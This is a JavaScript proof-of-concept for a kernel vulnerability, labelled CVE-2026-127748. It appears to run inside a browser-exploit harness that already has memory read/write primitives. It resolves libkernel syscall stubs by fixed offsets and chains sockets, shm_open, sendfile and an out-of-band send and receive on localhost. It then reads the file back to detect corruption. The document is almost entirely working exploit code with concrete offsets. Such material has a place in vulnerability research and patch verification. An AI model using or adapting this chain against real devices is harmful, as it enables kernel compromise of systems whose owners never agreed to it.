// CVE-2026-127748 PoC, linear plan (no native_call during prepare).
//
// fd order is deterministic on this harness: the first two sockets take 5/6,
// the file (shm_open, else /tmp open) takes 7, accept takes 8.
//
//   socket(5) socket(6)
//   shm_open("/glbrk45", O_CREAT|O_RDWR)  -> 7   (or /tmp open -> 7)
//   ftruncate(7,0x2000) write(pattern) lseek(0) read(before)
//   bind(5) listen(5) fcntl(5,O_NONBLOCK) connect(6) accept(5) -> 8
//   sendfile(7 -> 6, 1000) send(6,"A",MSG_OOB) send(6,filler,100)
//   recv(8,MSG_OOB) lseek(7,0) read(7,after)
const P46_PORT = 0x9c46;

function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;

  const fill = (p, n, seed) => {
    for (let i = 0; i < n; i++) write8(p + i, (i + seed) & 0xff);
  };
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };

  const SIZE = 0x2000;
  const pattern = malloc(SIZE);
  fill(pattern, SIZE, 0x41);
  const before = malloc(0x1000);
  const after = malloc(0x1000);
  const sa = malloc(16);
  write8(sa + 0, 16);
  write8(sa + 1, 2);                    // AF_INET
  write8(sa + 2, (P46_PORT >> 8) & 0xff);
  write8(sa + 3, P46_PORT & 0xff);
  write32(sa + 4, 0x0100007f);          // 127.0.0.1
  const oob = malloc(1); write8(oob, 0x41);
  const filler = malloc(0x100); fill(filler, 0x100, 0x42);
  const sbytes = malloc(8); write32(sbytes, 0); write32(sbytes + 4, 0);
  const recvb = malloc(0x100);
  const shm_name = str('/glbrk45');
  const tmp_name = str('/tmp/glbrk45.bin');

  // Stub RVAs from libkernel_web_stubs.js.
  const socket    = S(0x1bb10); // 97
  const connect   = S(0x1cbe0); // 98
  const bind      = S(0x1d210); // 104
  const listen    = S(0x1b710); // 106
  const accept    = S(0x1b430); // 30
  const fcntl     = S(0x1c3e0); // 92
  const open      = S(0x1bed0); // 5
  const read      = S(0x1b8d0); // 3
  const write     = S(0x1b830); // 4
  const lseek     = S(0x1cf50); // 478
  const ftruncate = S(0x1b9f0); // 480
  const shm_open  = S(0x1d9d0); // 482
  const sendto    = S(0x1d970); // 133
  const recvfrom  = S(0x1cd70); // 29
  const sendfile  = S(0x1da50); // 393

  globalThis.PROBE_OUTPUTS = [
    { tag: 'before', addr: before, length: 64 },
    { tag: 'after0', addr: after, length: 64 },
    { tag: 'after1', addr: after + 0x3c0, length: 64 },
    { tag: 'after2', addr: after + 0x3e0, length: 64 },
    { tag: 'after3', addr: after + 0x3e8, length: 64 },
    { tag: 'sbytes', addr: sbytes, length: 8 },
  ];

  return [
    { address: socket, args: [2, 1, 0], tag: 'socket_srv' },
    { address: socket, args: [2, 1, 0], tag: 'socket_cli' },
    { address: shm_open, args: [shm_name, 0x202, 0x180], tag: 'shm_open' },
    { address: open, args: [tmp_name, 0x602, 0x180], tag: 'open_tmp' },
    { address: ftruncate, args: [7, SIZE], tag: 'ftruncate' },
    { address: write, args: [7, pattern, SIZE], tag: 'write_pat' },
    { address: lseek, args: [7, 0, 0], tag: 'lseek0' },
    { address: read, args: [7, before, 0x1000], tag: 'read_before' },
    { address: bind, args: [5, sa, 16], tag: 'bind' },
    { address: listen, args: [5, 1], tag: 'listen' },
    { address: fcntl, args: [5, 4, 4], tag: 'fcntl_nb' },
    { address: connect, args: [6, sa, 16], tag: 'connect' },
    { address: accept, args: [5, 0, 0], tag: 'accept' },
    { address: sendfile, args: [7, 6, 0, 1000, 0, sbytes], stack_args: [0], tag: 'sendfile' },
    { address: sendto, args: [6, oob, 1, 1, 0, 0], tag: 'send_oob' },
    { address: sendto, args: [6, filler, 0x100, 0, 0, 0], tag: 'send_fill' },
    { address: recvfrom, args: [8, recvb, 0x100, 1, 0, 0], tag: 'recv_oob' },
    { address: lseek, args: [7, 0, 0], tag: 'lseek1' },
    { address: read, args: [7, after, 0x1000], tag: 'read_after' },
  ];
}
